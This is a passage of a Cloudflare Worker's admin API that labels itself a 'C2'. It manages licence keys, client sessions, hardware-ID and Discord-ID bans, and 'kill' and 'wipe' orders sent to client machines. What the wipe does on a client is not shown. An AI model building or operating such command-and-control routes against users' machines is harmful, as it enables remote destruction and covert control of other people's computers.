      return jsonResp({ ok: true, file: fname, bytes: bytes.byteLength });
    }

    if (method === "GET" && path === "/api/sessions") {
      const [c2State, sessions] = await Promise.all([loadC2State(env.SLTN_KV), loadSessions(env.SLTN_KV)]);
      return jsonResp({ now: Math.floor(Date.now() / 1000), motd: c2State.motd || "", lockdown: !!c2State.lockdown, sessions });
    }
    if (method === "GET" && path === "/api/log") {
      return jsonResp({ entries: (await env.SLTN_KV.get("state:logs", "json")) || [] });
    }
    if (method === "GET" && path === "/api/revoked_keys") {
      const c2State = await loadC2State(env.SLTN_KV);
      return jsonResp({ keys: c2State.revoked_keys || [] });
    }
    if (method === "POST" && path === "/api/genkey") {
      const b = await request.json().catch(() => ({}));
      return jsonResp(await performGenKey(env, b.plan || "7d", b.label || "", b.hwid || ""));
    }
    if (method === "POST" && path === "/api/motd") {
      const b = await request.json().catch(() => ({}));
      const c2State = await loadC2State(env.SLTN_KV);
      c2State.motd = String(b.motd || "").slice(0, 200);
      await Promise.all([saveC2State(env.SLTN_KV, c2State), appendLog(env.SLTN_KV, `admin set motd: ${c2State.motd}`)]);
      return jsonResp({ ok: true });
    }
    if (method === "POST" && path === "/api/lockdown") {
      const b = await request.json().catch(() => ({}));
      const c2State = await loadC2State(env.SLTN_KV);
      c2State.lockdown = Boolean(b.enabled);
      await Promise.all([saveC2State(env.SLTN_KV, c2State), appendLog(env.SLTN_KV, `admin lockdown=${c2State.lockdown}`)]);
      return jsonResp({ ok: true, lockdown: c2State.lockdown });
    }
    if (method === "POST" && path === "/api/revoke") {
      const b = await request.json().catch(() => ({}));
      const hwid = String(b.hwid || "").trim();
      const [c2State, sessions] = await Promise.all([loadC2State(env.SLTN_KV), loadSessions(env.SLTN_KV)]);
      if (hwid) banHwidAndLinked(c2State, sessions, hwid);
      await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `admin revoke ${hwid}`)]);
      return jsonResp({ ok: true });
    }
    if (method === "POST" && path === "/api/unrevoke") {
      const b = await request.json().catch(() => ({}));
      const hwid = String(b.hwid || "").trim();
      const [c2State, sessions] = await Promise.all([loadC2State(env.SLTN_KV), loadSessions(env.SLTN_KV)]);
      if (hwid) unbanHwidLinked(c2State, sessions, hwid);
      await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `admin unrevoke ${hwid}`)]);
      return jsonResp({ ok: true });
    }
    if (method === "POST" && path === "/api/ban_dc") {
      const b = await request.json().catch(() => ({}));
      const dc = cleanDiscordToken(b.dc);
      const [c2State, sessions] = await Promise.all([loadC2State(env.SLTN_KV), loadSessions(env.SLTN_KV)]);
      if (dc) {
        uniqPush(c2State.revoked_dc, dc);
        for (const s of sessions) {
          if (s.dc_id === dc) {
            s.revoked = true;
            uniqPush(c2State.revoked_hwids, s.hwid);
            uniqPush(c2State.revoked_anchors, s.anchor);
            uniqPush(c2State.revoked_fps, s.hw_fp);
          }
        }
      }
      await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `admin ban_dc ${dc}`)]);
      return jsonResp({ ok: true });
    }
    if (method === "POST" && path === "/api/wipe") {
      const b = await request.json().catch(() => ({}));
      const hwid = String(b.hwid || "").trim();
      const [c2State, sessions] = await Promise.all([loadC2State(env.SLTN_KV), loadSessions(env.SLTN_KV)]);
      if (hwid) {
        banHwidAndLinked(c2State, sessions, hwid);
        uniqPush(c2State.kill_hwids, hwid);
        for (const s of sessions) if (s.hwid === hwid) s.kill_ordered = true;
      }
      await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `admin wipe ${hwid}`)]);
      return jsonResp({ ok: true });
    }
    if (method === "POST" && path === "/api/revoke_key") {
      const b = await request.json().catch(() => ({}));
      const tag = String(b.key_tag || "").trim().toUpperCase();
      const [c2State, sessions] = await Promise.all([loadC2State(env.SLTN_KV), loadSessions(env.SLTN_KV)]);
      if (tag) uniqPush(c2State.revoked_keys, tag);
      for (const s of sessions) if (s.key_tag && s.key_tag.toUpperCase() === tag) s.revoked = true;
      await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `admin revoke-key ${tag}`)]);
      return jsonResp({ ok: true });
    }
    if (method === "POST" && path === "/api/unrevoke_key") {
      const b = await request.json().catch(() => ({}));
      const tag = String(b.key_tag || "").trim().toUpperCase();
      const [c2State, sessions] = await Promise.all([loadC2State(env.SLTN_KV), loadSessions(env.SLTN_KV)]);
      c2State.revoked_keys = c2State.revoked_keys.filter((k) => k.toUpperCase() !== tag);
      for (const s of sessions) if (s.key_tag && s.key_tag.toUpperCase() === tag) s.revoked = false;
      await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `admin unrevoke-key ${tag}`)]);
      return jsonResp({ ok: true });
    }
    if (method === "POST" && path === "/api/kill") {
      const b = await request.json().catch(() => ({}));
      const hwid = String(b.hwid || "").trim();
      const [c2State, sessions] = await Promise.all([loadC2State(env.SLTN_KV), loadSessions(env.SLTN_KV)]);
      if (hwid) uniqPush(c2State.kill_hwids, hwid);
      for (const s of sessions) if (s.hwid === hwid) s.kill_ordered = true;
      await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `admin kill ${hwid}`)]);
      return jsonResp({ ok: true });
    }
    if (method === "POST" && path === "/api/kick") {
      const b = await request.json().catch(() => ({}));
      const id = String(b.id || "");
      const sessions = (await loadSessions(env.SLTN_KV)).filter((s) => s.id !== id);
      await saveSessions(env.SLTN_KV, sessions);
      return jsonResp({ ok: true });
    }
    if (method === "POST" && path === "/api/clear_dead") {
      const now = Math.floor(Date.now() / 1000);
      const sessions = (await loadSessions(env.SLTN_KV)).filter((s) => now - (s.last_seen || 0) <= 60);
      await saveSessions(env.SLTN_KV, sessions);
      return jsonResp({ ok: true });
    }
    if (method === "POST" && path === "/api/discord_test") {
      const ok = await postDiscordWebhook(env.DISCORD_WEBHOOK, "Cloudflare Edge Webhook Test", 5763719, "Cloudflare C2 Worker is online and connected.", []);
      return jsonResp({ ok });
    }
    if (method === "POST" && path === "/api/discord/register") {
      if (!env.DISCORD_APP_ID || !env.DISCORD_BOT_TOKEN) return jsonResp({ ok: false, error: "DISCORD_APP_ID or DISCORD_BOT_TOKEN missing" });
      const r = await fetch(`https://discord.com/api/v10/applications/${env.DISCORD_APP_ID}/commands`, {
        method: "PUT",
        headers: { "Content-Type": "application/json", Authorization: `Bot ${env.DISCORD_BOT_TOKEN}` },
        body: JSON.stringify(SLASH_COMMANDS),
      });
      return jsonResp({ ok: r.ok, status: r.status });
    }

    return new Response("Not found", { status: 404 });
  },
};
